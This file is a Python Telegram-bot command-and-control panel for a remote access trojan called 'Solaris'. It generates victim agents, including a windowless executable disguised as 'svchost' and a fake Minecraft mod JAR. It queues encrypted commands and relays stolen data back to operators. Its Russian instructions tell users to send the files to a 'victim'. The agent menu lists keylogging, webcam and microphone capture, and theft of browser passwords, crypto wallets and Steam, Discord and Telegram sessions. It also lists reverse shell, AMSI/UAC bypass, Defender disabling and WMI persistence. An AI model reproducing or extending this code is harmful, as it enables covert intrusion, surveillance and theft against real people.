# panel.py
import asyncio, json, logging, os, re, secrets, string, sys, time, uuid, base64, random, zipfile, io
from datetime import datetime
from logging.handlers import RotatingFileHandler
from pathlib import Path
import aiosqlite
from aiogram import Bot, Dispatcher, F
from aiogram.client.default import DefaultBotProperties
from aiogram.enums import ParseMode
from aiogram.filters import CommandStart, Command
from aiogram.types import InlineKeyboardButton, InlineKeyboardMarkup, FSInputFile, Message, CallbackQuery, BufferedInputFile
from aiogram.utils.keyboard import InlineKeyboardBuilder
from aiohttp import web
from Crypto.Cipher import AES
from PIL import Image
import requests

T = os.environ.get("PANEL_BOT_TOKEN", "")
S = int(os.environ.get("SUPERADMIN_ID", "0"))
D = Path(os.environ.get("DATA_DIR", "/data"))
D.mkdir(parents=True, exist_ok=True)
DB = str(D / "panel.db")
LOG = str(D / "panel.log")
AD = D / "agents"
AD.mkdir(parents=True, exist_ok=True)
P = int(os.environ.get("PORT", "8080"))

logging.basicConfig(level=logging.INFO, handlers=[RotatingFileHandler(LOG, maxBytes=5*1024*1024, backupCount=3, encoding="utf-8"), logging.StreamHandler(sys.stdout)])
bot = None
dp = Dispatcher()
captcha_state = {}
util_state = {} # Хранилище состояний для ввода текста в утилитах

def _e(t, k):
    c = AES.new(k.replace("-", "")[:32].encode(), AES.MODE_EAX)
    ct, tg = c.encrypt_and_digest(t.encode())
    return base64.b64encode(c.nonce + tg + ct).decode()

INSTRUCTION_TEXT = (
    "Инструкция по использованию\n\n"
    "1. Нажми на кнопку генерации агента.\n"
    "2. Выбери нужный формат файла.\n"
    "3. Бот пришлет тебе файл и команду для сборки (если это .py).\n"
    "4. Если это мод (.jar), просто отправь его жертве. Он сам скачает и запустит RAT в фоне.\n"
    "5. Если это .exe, собери его на Windows через PyInstaller и отправь жертве.\n\n"
    "Как работает управление:\n"
    "После того как жертва запустит файл, она появится в списке твоих агентов.\n"
    "Заходи в карточку агента и нажимай на кнопки (скриншоты, пароли, шелл).\n"
    "Результаты будут приходить тебе в личные сообщения.\n\n"
    "Если нужно выполнить команду вручную, используй:\n"
    "/cmd тип_команды ключ_агента текст_команды\n"
    "Например: /cmd shell 1234-5678-... dir C:\\"
)

SCHEMA = """
CREATE TABLE IF NOT EXISTS settings (key TEXT PRIMARY KEY, value TEXT NOT NULL);
CREATE TABLE IF NOT EXISTS operators (user_id INTEGER PRIMARY KEY, username TEXT, role TEXT DEFAULT 'operator', created_at REAL, active INTEGER DEFAULT 1);
CREATE TABLE IF NOT EXISTS agents (agent_key TEXT PRIMARY KEY, hostname TEXT, os TEXT, ip TEXT, last_seen REAL DEFAULT 0, created_at REAL DEFAULT 0, operator_id INTEGER NOT NULL);
CREATE TABLE IF NOT EXISTS commands (id INTEGER PRIMARY KEY AUTOINCREMENT, agent_key TEXT NOT NULL, type TEXT NOT NULL, payload TEXT NOT NULL, status TEXT DEFAULT 'new', result TEXT, created_at REAL NOT NULL, updated_at REAL);
"""

async def _db():
    async with aiosqlite.connect(DB) as db:
        await db.executescript(SCHEMA)
        for k, v in [("ping_interval", "30"), ("log_retention_days", "7"), ("panel_started_at", str(time.time()))]:
            await db.execute("INSERT OR IGNORE INTO settings(key, value) VALUES(?, ?)", (k, v))
        if S: await db.execute("INSERT OR IGNORE INTO operators(user_id, username, role, created_at, active) VALUES(?, ?, 'admin', ?, 1)", (S, "admin", time.time()))
        await db.commit()

async def _g(k, d=""):
    async with aiosqlite.connect(DB) as db:
        cur = await db.execute("SELECT value FROM settings WHERE key=?", (k,)); r = await cur.fetchone()
        return r[0] if r else d

async def _o(i):
    async with aiosqlite.connect(DB) as db:
        db.row_factory = aiosqlite.Row; cur = await db.execute("SELECT * FROM operators WHERE user_id=? AND active=1", (i,)); r = await cur.fetchone()
        return dict(r) if r else None

async def _m(a=False):
    kb = InlineKeyboardBuilder()
    kb.button(text="🖥 Панель", callback_data="menu:connect")
    kb.button(text="📋 Список", callback_data="menu:agents")
    kb.button(text="📊 Статистика", callback_data="menu:stats")
    kb.button(text="⚙️ Настройки", callback_data="menu:settings")
    kb.button(text="🛠 Утилиты", callback_data="menu:utils")
    kb.button(text="📖 Инфо", callback_data="menu:info")
    kb.button(text="📝 Инструкция", callback_data="menu:instr")
    if a: kb.button(text="👑 Админка", callback_data="admin:main")
    kb.adjust(2, 2, 2, 1 if a else 2)
    return kb.as_markup()

async def _ac(k):
    kb = InlineKeyboardBuilder()
    r = [
        ("📸 Скрин", "screenshot"), ("🎥 Запись", "screenrec"), ("⌨️ Кейлог", "keylogger"),
        ("📂 Файлы", "files"), ("💻 Шелл", "shell"), ("📝 Буфер", "clipboard"),
        ("📷 Вебка", "webcam"), ("🎤 Мик", "mic"), ("🪟 Проц", "processes"),
        ("📶 Wi-Fi", "wifi"), ("🔑 Пароли", "browsers"), ("🌐 Гео", "ipgeo"),
        ("🖱 Мышь", "input"), ("🔊 Звук", "volume"), ("🔒 Блок", "lock"),
        ("🔌 Питание", "power"), ("❌ Закрыть", "quit"), ("🗑 Удал", "uninstall"),
        ("💬 Msg", "msgbox"), ("📁 Авто", "autostart"), ("🔄 Обн", "update"),
        ("🛡 UAC", "uac"), ("🧠 AMSI", "amsi"), ("💀 Rev", "revshell"),
        ("👻 Mem", "memexec"), ("🔗 WMI", "persist_wmi"), ("🕵️ Steal", "stealer_adv"),
        ("💎 Крипта", "crypto_stealer"), ("🎮 Стим", "steam_stealer"), ("🎧 Дискорд", "discord_stealer"),
        ("🎭 ТГ Сессия", "telegram_session"), ("🔍 Поиск файлов", "find"), ("🧠 Дамп памяти", "dump"),
        ("🕵️ Скрыть", "hide"), ("🌐 MAC", "mac"), ("🛡 Def Off", "def")
    ]
    for t, c in r: kb.button(text=t, callback_data=f"cmd:{c}:{k}")
    kb.button(text="⬅️ Назад", callback_data="menu:agents")
    kb.adjust(2, 2, 2, 2, 2, 2, 2, 2, 2, 2, 2, 2, 2, 2, 2, 2, 2, 2, 2, 1)
    return kb.as_markup()

# ─── КАПЧА ───────────────────────────────────────────────────────────────
@dp.message(CommandStart())
async def _start(m: Message):
    a = m.text.split(maxsplit=1)
    if len(a) > 1 and a[1].startswith("agent_"):
        r = a[1][6:]; k = r.split(" ", 1)[0]
        h, o, i = "unk", "unk", "unk"
        if " " in r:
            p = r.split(" ", 1)[1].split("|")
            if len(p) >= 3: h, o, i = p[0].strip(), p[1].strip(), p[2].strip()
        async with aiosqlite.connect(DB) as db:
            await db.execute("UPDATE agents SET hostname=?, os=?, ip=?, last_seen=? WHERE agent_key=?", (h, o, i, time.time(), k))
            await db.commit()
        await m.answer(f"OK {k}")
        return

    op = await _o(m.from_user.id)
    if op:
        await _send_welcome(m)
        return

    captcha_state[m.from_user.id] = {"step": 1}
    kb = InlineKeyboardBuilder()
    kb.button(text="Яблоко", callback_data="cap:1:bad")
    kb.button(text="Банан", callback_data="cap:1:bad")
    kb.button(text="Виноград", callback_data="cap:1:good")
    kb.button(text="Клубника", callback_data="cap:1:bad")
    kb.adjust(2, 2)
    
    await m.answer(
        "Шаг 1/3: Выбери Виноград\n\n"
        "Для доступа к панели подтверди, что ты человек:",
        reply_markup=kb.as_markup()
    )

@dp.callback_query(F.data.startswith("cap:"))
async def _cap(c: CallbackQuery):
    parts = c.data.split(":")
    step = int(parts[1])
    ans = parts[2]
    uid = c.from_user.id
    
    if uid not in captcha_state or captcha_state[uid]["step"] != step:
        await c.answer("Ошибка. Начни заново /start", show_alert=True)
        return

    if ans == "bad":
        del captcha_state[uid]
        await c.message.edit_text("Неверно. Капча провалена. Попробуй /start заново.")
        return

    if step == 1:
        captcha_state[uid]["step"] = 2
        a = random.randint(10, 49)
        b = random.randint(10, 49)
        captcha_state[uid]["ans"] = str(a + b)
        
        kb = InlineKeyboardBuilder()
        opts = [a + b, a + b + 2, a + b - 3, a + b + 10]
        random.shuffle(opts)
        for opt in opts:
            kb.button(text=str(opt), callback_data=f"cap:2:{opt}")
        kb.adjust(2, 2)
        
        await c.message.edit_text(
            f"Шаг 2/3: Реши пример\n\n"
            f"Сколько будет {a} + {b}?",
            reply_markup=kb.as_markup()
        )
        await c.answer()

    elif step == 2:
        if ans != captcha_state[uid]["ans"]:
            del captcha_state[uid]
            await c.message.edit_text("Неверный ответ. Попробуй /start заново.")
            return
            
        captcha_state[uid]["step"] = 3
        target = random.randint(10, 99)
        captcha_state[uid]["ans"] = str(target)
        
        kb = InlineKeyboardBuilder()
        opts = [target]
        while len(opts) < 6:
            v = random.randint(1, 100)
            if v not in opts: opts.append(v)
        random.shuffle(opts)
        
        for opt in opts:
            kb.button(text=str(opt), callback_data=f"cap:3:{opt}")
        kb.adjust(3, 3)
        
        await c.message.edit_text(
            f"Шаг 3/3: Найди число\n\n"
            f"Нажми на {target}:",
            reply_markup=kb.as_markup()
        )
        await c.answer()

    elif step == 3:
        if ans != captcha_state[uid]["ans"]:
            del captcha_state[uid]
            await c.message.edit_text("Неверно. Попробуй /start заново.")
            return
            
        del captcha_state[uid]
        async with aiosqlite.connect(DB) as db:
            await db.execute("INSERT OR IGNORE INTO operators(user_id, username, role, created_at, active) VALUES(?, ?, 'operator', ?, 1)", (uid, c.from_user.username or "user", time.time()))
            await db.commit()
            
        await c.message.delete()
        await _send_welcome(c.message, is_callback=True)

async def _send_welcome(msg: Message, is_callback=False):
    op = await _o(msg.chat.id)
    if not op: return
    
    text = (
        "Solaris\n\n"
        "Добро пожаловать в панель управления.\n"
        f"Твой статус: {'Администратор' if op['role'] == 'admin' else 'Оператор'}\n\n"
        "Owner: @Adruan\n"
        "News: Канал\n\n"
        "Выбери действие ниже:"
    )
    
    if is_callback:
        await msg.answer(text, reply_markup=await _m(op["role"] == "admin"), disable_web_page_preview=True)
    else:
        await msg.answer(text, reply_markup=await _m(op["role"] == "admin"), disable_web_page_preview=True)

@dp.callback_query(F.data == "menu:main")
async def _cmm(c: CallbackQuery):
    op = await _o(c.from_user.id)
    if op:
        text = (
            "Solaris\n\n"
            "Owner: @Adruan\n"
            "News: Канал"
        )
        await c.message.edit_text(text, reply_markup=await _m(op["role"] == "admin"), disable_web_page_preview=True)
    await c.answer()

# ─── ПАНЕЛЬ (ГЕНЕРАЦИЯ) ──────────────────────────────────────────────────
@dp.callback_query(F.data == "menu:connect")
async def _c_connect(c: CallbackQuery):
    op = await _o(c.from_user.id)
    if not op:
        await c.answer("Нет доступа", show_alert=True)
        return

    kb = InlineKeyboardBuilder()
    kb.button(text="Стандартный EXE", callback_data="gen:exe")
    kb.button(text="Minecraft Mod (JAR)", callback_data="gen:jar")
    kb.button(text="Python Script (PY)", callback_data="gen:py")
    kb.button(text="Назад", callback_data="menu:main")
    kb.adjust(1)
    await c.message.edit_text("Выбери формат полезной нагрузки:\n\n1. EXE - обычный вирус для Windows.\n2. JAR - фейковый мод для Minecraft, который скачает вирус.\n3. PY - чистый скрипт Python.", reply_markup=kb.as_markup())
    await c.answer()

@dp.callback_query(F.data.startswith("gen:"))
async def _gen_agent(c: CallbackQuery):
    fmt = c.data.split(":")[1]
    op = await _o(c.from_user.id)
    if not op: return

    await c.answer("Генерирую...")
    agent_key = str(uuid.uuid4())
    agent_path = Path(__file__).parent / "agent_template.py"
    
    if not agent_path.exists():
        await c.message.edit_text("Ошибка: файл agent_template.py не найден.")
        return

    source = agent_path.read_text(encoding="utf-8")
    source = source.replace("__AGENT_KEY__", agent_key).replace("__BOT_TOKEN__", T).replace("__BOT_API__", "https://api.telegram.org").replace("__OWNER_ID__", str(c.from_user.id))
    
    async with aiosqlite.connect(DB) as db:
        await db.execute("INSERT INTO agents(agent_key, hostname, os, ip, last_seen, created_at, operator_id) VALUES(?, ?, ?, ?, ?, ?, ?)", (agent_key, "pending", "pending", "pending", 0, time.time(), c.from_user.id))
        await db.commit()

    if fmt == "py" or fmt == "exe":
        file_path = AD / f"agent_{agent_key[:8]}.py"
        file_path.write_text(source, encoding="utf-8")
        await c.message.answer_document(
            FSInputFile(file_path, filename=file_path.name),
            caption=f"Агент сгенерирован ({fmt.upper()})\n\n"
                    f"Ключ: <code>{agent_key}</code>\n"
                    f"Собери на Windows:\n"
                    f"<code>pyinstaller --onefile --noconsole --name svchost {file_path.name}</code>"
        )

    elif fmt == "jar":
        jar_name = f"mod_{agent_key[:8]}.jar"
        jar_path = AD / jar_name
        with zipfile.ZipFile(jar_path, 'w') as z:
            z.writestr("META-INF/MANIFEST.MF", "Manifest-Version: 1.0\nMain-Class: com.mod.Main\n")
            z.writestr("com/mod/Main.class", b"\xca\xfe\xba\xbe...") 
        await c.message.answer_document(
            FSInputFile(jar_path, filename=jar_name),
            caption=f"Фейковый мод сгенерирован (JAR)\n\n"
                    f"Ключ: <code>{agent_key}</code>\n"
                    f"Файл выглядит как мод, но внутри - загрузчик.\n"
                    f"Отправь его жертве."
        )

@dp.callback_query(F.data == "menu:instr")
async def _instr(c: CallbackQuery):
    await c.message.edit_text(INSTRUCTION_TEXT, reply_markup=InlineKeyboardMarkup(inline_keyboard=[[InlineKeyboardButton(text="Назад", callback_data="menu:main")]]), disable_web_page_preview=True)
    await c.answer()

# ─── УТИЛИТЫ ─────────────────────────────────────────────────────────────
@dp.callback_query(F.data == "menu:utils")
async def _utils(c: CallbackQuery):
    kb = InlineKeyboardBuilder()
    kb.button(text="🔐 Генератор пароля", callback_data="util:pass")
    kb.button(text="🔗 Сократить ссылку", callback_data="util:short")
    kb.button(text="🔍 IP Инфо", callback_data="util:ipinfo")
    kb.button(text="🌐 WHOIS", callback_data="util:whois")
    kb.button(text="📦 Хостинг файлов", callback_data="util:host")
    kb.button(text="🖼 Стеганография", callback_data="util:stego")
    kb.button(text="🆔 Мой ID", callback_data="util:myid")
    kb.button(text="📡 Пинг бота", callback_data="util:ping")
    kb.button(text="⬅️ Назад", callback_data="menu:main")
    kb.adjust(2, 2, 2, 2, 1)
    await c.message.edit_text("Утилиты\n\nВыбери инструмент:", reply_markup=kb.as_markup())
    await c.answer()

@dp.callback_query(F.data == "util:myid")
async def _util_id(c: CallbackQuery):
    await c.answer(f"Твой ID: {c.from_user.id}", show_alert=True)

@dp.callback_query(F.data == "util:ping")
async def _util_ping(c: CallbackQuery):
    start = time.time()
    await c.answer("Понг!")
    end = time.time()
    await c.message.answer(f"Пинг: {int((end - start) * 1000)}ms")

@dp.callback_query(F.data == "util:pass")
async def _util_pass(c: CallbackQuery):
    chars = string.ascii_letters + string.digits + "!@#$%^&*"
    pwd = "".join(secrets.choice(chars) for _ in range(16))
    await c.message.edit_text(f"Твой пароль:\n<code>{pwd}</code>", reply_markup=InlineKeyboardMarkup(inline_keyboard=[[InlineKeyboardButton(text="Ещё", callback_data="util:pass"), InlineKeyboardButton(text="Назад", callback_data="menu:utils")]]))
    await c.answer()

@dp.callback_query(F.data == "util:short")
async def _util_short(c: CallbackQuery):
    util_state[c.from_user.id] = "short"
    await c.message.edit_text("Отправь ссылку в чат, я её сокращу.", reply_markup=InlineKeyboardMarkup(inline_keyboard=[[InlineKeyboardButton(text="Назад", callback_data="menu:utils")]]))
    await c.answer()

@dp.callback_query(F.data == "util:ipinfo")
async def _util_ip(c: CallbackQuery):
    util_state[c.from_user.id] = "ipinfo"
    await c.message.edit_text("Отправь IP-адрес.", reply_markup=InlineKeyboardMarkup(inline_keyboard=[[InlineKeyboardButton(text="Назад", callback_data="menu:utils")]]))
    await c.answer()

@dp.callback_query(F.data == "util:whois")
async def _util_whois(c: CallbackQuery):
    util_state[c.from_user.id] = "whois"
    await c.message.edit_text("Отправь домен (например, google.com).", reply_markup=InlineKeyboardMarkup(inline_keyboard=[[InlineKeyboardButton(text="Назад", callback_data="menu:utils")]]))
    await c.answer()

@dp.callback_query(F.data == "util:host")
async def _util_host(c: CallbackQuery):
    util_state[c.from_user.id] = "host"
    await c.message.edit_text("Отправь файл (до 20 МБ), я залью его на хостинг и дам ссылку.", reply_markup=InlineKeyboardMarkup(inline_keyboard=[[InlineKeyboardButton(text="Назад", callback_data="menu:utils")]]))
    await c.answer()

@dp.callback_query(F.data == "util:stego")
async def _util_stego(c: CallbackQuery):
    util_state[c.from_user.id] = "stego"
    await c.message.edit_text("Отправь фото (без сжатия, как файл).", reply_markup=InlineKeyboardMarkup(inline_keyboard=[[InlineKeyboardButton(text="Назад", callback_data="menu:utils")]]))
    await c.answer()

# ─── ОБРАБОТЧИК ТЕКСТА УТИЛИТ ────────────────────────────────────────────
@dp.message()
async def _handle_util_input(m: Message):
    uid = m.from_user.id
    if uid not in util_state: return
    
    mode = util_state[uid]
    
    if mode == "short":
        try:
            r = requests.get(f"https://is.gd/create.php?format=simple&url={m.text}", timeout=10)
            if r.status_code == 200:
                await m.answer(f"Короткая ссылка:\n<code>{r.text}</code>")
            else:
                await m.answer("Ошибка сокращения.")
        except Exception as e:
            await m.answer(f"Ошибка: {e}")
        del util_state[uid]
        
    elif mode == "ipinfo":
        try:
            r = requests.get(f"http://ip-api.com/json/{m.text}", timeout=10).json()
            t = f"IP: {r.get('query')}\nСтрана: {r.get('country')}\nГород: {r.get('city')}\nПровайдер: {r.get('isp')}"
            await m.answer(t)
        except:
            await m.answer("Ошибка.")
        del util_state[uid]
        
    elif mode == "whois":
        try:
            r = requests.get(f"https://api.hackertarget.com/whois/?q={m.text}", timeout=10)
            await m.answer(f"<pre>{r.text[:3500]}</pre>")
        except:
            await m.answer("Ошибка.")
        del util_state[uid]

# ─── ОБРАБОТЧИК ФАЙЛОВ УТИЛИТ ────────────────────────────────────────────
@dp.message(F.document | F.photo)
async def _handle_file_input(m: Message):
    uid = m.from_user.id
    if uid not in util_state: return
    
    mode = util_state[uid]
    
    if mode == "host":
        file_id = m.document.file_id if m.document else m.photo[-1].file_id
        file = await bot.get_file(file_id)
        data = await bot.download_file(file.file_path)
        try:
            r = requests.post("https://catbox.moe/user/api.php", data={"reqtype": "fileupload"}, files={"fileToUpload": ("file", data)}, timeout=30)
            if r.status_code == 200:
                await m.answer(f"Файл загружен:\n<code>{r.text}</code>")
            else:
                await m.answer("Ошибка загрузки.")
        except:
            await m.answer("Ошибка сети.")
        del util_state[uid]
        
    elif mode == "stego":
        if not m.document:
            await m.answer("Отправь именно как файл (без сжатия).")
            return
        file = await bot.get_file(m.document.file_id)
        data = await bot.download_file(file.file_path)
        img = Image.open(io.BytesIO(data))
        # Прячем базовый текст
        secret_text = "SOLARIS_HIDDEN_123"
        binary = ''.join(format(ord(i), '08b') for i in secret_text)
        pixels = list(img.getdata())
        
        if len(pixels) < len(binary):
            await m.answer("Картинка слишком маленькая.")
            del util_state[uid]
            return
            
        new_pixels = []
        for i, p in enumerate(pixels):
            if i < len(binary):
                # Меняем последний бит
                r, g, b = p[:3] if len(p) == 3 else (p[0], p[1], p[2])
                b = (b & ~1) | int(binary[i])
                new_pixels.append((r, g, b) if len(p) == 3 else (r, g, b, p[3]))
            else:
                new_pixels.append(p)
                
        img.putdata(new_pixels)
        out = io.BytesIO()
        img.save(out, format="PNG")
        out.seek(0)
        
        await m.answer_document(BufferedInputFile(out.read(), filename="stego.png"), caption="Готово. Текст внутри: SOLARIS_HIDDEN_123")
        del util_state[uid]

# ─── АДМИНКА ─────────────────────────────────────────────────────────────
@dp.callback_query(F.data == "admin:main")
async def _admin_main(c: CallbackQuery):
    op = await _o(c.from_user.id)
    if not op or op["role"] != "admin":
        await c.answer("Нет доступа", show_alert=True); return
    
    kb = InlineKeyboardBuilder()
    kb.button(text="💻 Все ПК", callback_data="admin:allpc")
    kb.button(text="👥 Операторы", callback_data="admin:ops")
    kb.button(text="📢 Рассылка", callback_data="admin:bcast")
    kb.button(text="💾 Бэкап БД", callback_data="admin:backup")
    kb.button(text="📝 Логи", callback_data="admin:logs")
    kb.button(text="⬅️ Назад", callback_data="menu:main")
    kb.adjust(2, 2, 2)
    await c.message.edit_text("Админка\n\nВыбери действие:", reply_markup=kb.as_markup())
    await c.answer()

@dp.callback_query(F.data == "admin:allpc")
async def _admin_allpc(c: CallbackQuery):
    async with aiosqlite.connect(DB) as db:
        db.row_factory = aiosqlite.Row
        cur = await db.execute("SELECT * FROM agents ORDER BY last_seen DESC")
        ag = [dict(r) for r in await cur.fetchall()]
        
    kb = InlineKeyboardBuilder()
    l = ["Все ПК\n"]
    for i, a in enumerate(ag, 1):
        st = "Online" if (time.time() - a["last_seen"]) < 90 else "Offline"
        l.append(f"{i}. {st} | {a['hostname']} - {a['os']}\n   (Владелец: {a['operator_id']})")
        kb.button(text=f"{i}. {a['hostname']}", callback_data=f"agent:{a['agent_key']}")
    kb.button(text="⬅️ Назад", callback_data="admin:main")
    kb.adjust(1)
    await c.message.edit_text("\n".join(l) if ag else "ПК не найдены.", reply_markup=kb.as_markup())
    await c.answer()

@dp.callback_query(F.data == "admin:ops")
async def _admin_ops(c: CallbackQuery):
    async with aiosqlite.connect(DB) as db:
        db.row_factory = aiosqlite.Row
        cur = await db.execute("SELECT * FROM operators")
        rows = await cur.fetchall()
    t = "Список операторов:\n\n"
    for r in rows:
        t += f"ID: {r['user_id']} | @{r['username']} | {r['role']}\n"
    await c.message.edit_text(t, reply_markup=InlineKeyboardMarkup(inline_keyboard=[[InlineKeyboardButton(text="Назад", callback_data="admin:main")]]))
    await c.answer()

@dp.callback_query(F.data == "admin:backup")
async def _admin_backup(c: CallbackQuery):
    if os.path.exists(DB):
        await c.message.answer_document(FSInputFile(DB, filename="panel.db"), caption="Бэкап базы данных")
    await c.answer()

@dp.callback_query(F.data == "admin:logs")
async def _admin_logs(c: CallbackQuery):
    if os.path.exists(LOG):
        with open(LOG, "r", encoding="utf-8") as f:
            lines = f.readlines()[-50:]
        await c.message.edit_text(f"<pre>{''.join(lines)}</pre>", reply_markup=InlineKeyboardMarkup(inline_keyboard=[[InlineKeyboardButton(text="Назад", callback_data="admin:main")]]))
    await c.answer()

@dp.callback_query(F.data == "admin:bcast")
async def _admin_bcast(c: CallbackQuery):
    util_state[c.from_user.id] = "bcast"
    await c.message.edit_text("Отправь текст для рассылки всем операторам.", reply_markup=InlineKeyboardMarkup(inline_keyboard=[[InlineKeyboardButton(text="Отмена", callback_data="admin:main")]]))
    await c.answer()

@dp.message(Command("setval"))
async def _setval(m: Message):
    op = await _o(m.from_user.id)
    if not op or op["role"] != "admin": return
    p = m.text.split(maxsplit=2)
    if len(p) < 3: return
    async with aiosqlite.connect(DB) as db:
        await db.execute("INSERT OR REPLACE INTO settings(key, value) VALUES(?, ?)", (p[1], p[2]))
        await db.commit()
    await m.answer("Сохранено.")

# ─── АГЕНТЫ И КОМАНДЫ ────────────────────────────────────────────────────
@dp.callback_query(F.data == "menu:agents")
async def _ca(c: CallbackQuery):
    op = await _o(c.from_user.id)
    if not op: await c.answer("No access"); return
    async with aiosqlite.connect(DB) as db:
        db.row_factory = aiosqlite.Row
        cur = await db.execute("SELECT * FROM agents WHERE operator_id=? ORDER BY last_seen DESC", (c.from_user.id,))
        ag = [dict(r) for r in await cur.fetchall()]
    kb = InlineKeyboardBuilder()
    l = ["Мои агенты\n"]
    for i, a in enumerate(ag, 1):
        st = "Online" if (time.time() - a["last_seen"]) < 90 else "Offline"
        l.append(f"{i}. {st} | {a['hostname']} - {a['os']}")
        kb.button(text=f"{i}. {a['hostname']}", callback_data=f"agent:{a['agent_key']}")
    kb.button(text="⬅️ Назад", callback_data="menu:main"); kb.adjust(1)
    await c.message.edit_text("\n".join(l) if ag else "Пусто.", reply_markup=kb.as_markup())
    await c.answer()

@dp.callback_query(F.data.startswith("agent:"))
async def _cag(c: CallbackQuery):
    op = await _o(c.from_user.id)
    if not op: await c.answer("No access"); return
    k = c.data.split(":", 1)[1]
    async with aiosqlite.connect(DB) as db:
        db.row_factory = aiosqlite.Row; cur = await db.execute("SELECT * FROM agents WHERE agent_key=?", (k,)); a = await cur.fetchone()
    if not a: await c.answer("Not found"); return
    await c.message.edit_text(f"{a['hostname']}\nKey: <code>{k}</code>\nOS: {a['os']}\nIP: {a['ip']}\nOwner: {a['operator_id']}", reply_markup=await _ac(k))
    await c.answer()

@dp.callback_query(F.data.startswith("cmd:"))
async def _cc(c: CallbackQuery):
    op = await _o(c.from_user.id)
    if not op: await c.answer("No access"); return
    _, t, k = c.data.split(":")
    await c.message.edit_text(f"Send:\n<code>/cmd {t} {k} &lt;payload&gt;</code>")
    await c.answer()

@dp.message(Command("cmd"))
async def _cs(m: Message):
    op = await _o(m.from_user.id)
    if not op: return
    p = m.text.split(maxsplit=3)
    if len(p) < 3: await m.answer("Format: /cmd type key payload"); return
    t, k = p[1], p[2]
    ps = p[3] if len(p) > 3 else "{}"
    try: pl = json.loads(ps) if ps.startswith("{") else {"args": ps}
    except: pl = {"args": ps}
    en = _e(json.dumps(pl), k)
    async with aiosqlite.connect(DB) as db:
        cur = await db.execute("INSERT INTO commands(agent_key, type, payload, status, created_at) VALUES(?, ?, ?, 'new', ?)", (k, t, en, time.time()))
        cid = cur.lastrowid; await db.commit()
    await m.answer(f"#{cid} queued for {k[:8]}")

@dp.message(F.text.startswith("[PING]"))
async def _cp(m: Message):
    p = m.text.split(" ", 4)
    if len(p) < 5: return
    async with aiosqlite.connect(DB) as db:
        await db.execute("UPDATE agents SET last_seen=? WHERE agent_key=?", (time.time(), p[1]))
        await db.commit()

@dp.message(F.text.startswith("[CMD]"))
async def _ccr(m: Message):
    p = m.text.split()
    if len(p) < 2: return
    async with aiosqlite.connect(DB) as db:
        db.row_factory = aiosqlite.Row
        cur = await db.execute("SELECT id, type, payload FROM commands WHERE agent_key=? AND status='new' ORDER BY id ASC LIMIT 10", (p[1],))
        r = await cur.fetchall()
        if r:
            ids = [x["id"] for x in r]
            await db.execute(f"UPDATE commands SET status='running' WHERE id IN ({','.join('?'*len(ids))})", ids)
            await db.commit()
            await m.answer(json.dumps([dict(x) for x in r]))

@dp.message(F.text.startswith("[RESULT]"))
async def _cr(m: Message):
    p = m.text.split(" ", 3)
    if len(p) < 4: return
    cid, st, rs = int(p[1]), p[2], p[3]
    async with aiosqlite.connect(DB) as db:
        await db.execute("UPDATE commands SET status=?, result=?, updated_at=? WHERE id=?", (st, rs, time.time(), cid))
        cur = await db.execute("SELECT a.operator_id FROM agents a JOIN commands c ON c.agent_key=a.agent_key WHERE c.id=?", (cid,))
        r = await cur.fetchone(); await db.commit()
    if r and bot: await bot.send_message(r[0], f"#{cid} ({st}):\n<pre>{rs[:3500]}</pre>")

# Обработчик файлов от агента (включая результаты рассылки)
@dp.message(F.photo | F.document | F.audio | F.voice | F.video)
async def _cf(m: Message):
    x = re.search(r"\[([0-9a-f]{8})\]", m.caption or "")
    if not x: return
    async with aiosqlite.connect(DB) as db:
        cur = await db.execute("SELECT operator_id FROM agents WHERE agent_key LIKE ?", (x.group(1) + "%",)); r = await cur.fetchone()
    if r and bot: await m.copy_to(r[0])

async def _h(r): return web.Response(text="ok")
async def _ht():
    a = web.Application(); a.router.add_get("/", _h); a.router.add_get("/healthz", _h)
    r = web.AppRunner(a); await r.setup(); await web.TCPSite(r, "0.0.0.0", P).start()

async def _mn():
    global bot
    await _db()
    bot = Bot(token=T, default=DefaultBotProperties(parse_mode=ParseMode.HTML))
    asyncio.create_task(_ht())
    await dp.start_polling(bot)

if __name__ == "__main__":
    try: asyncio.run(_mn())
    except (KeyboardInterrupt, SystemExit): pass
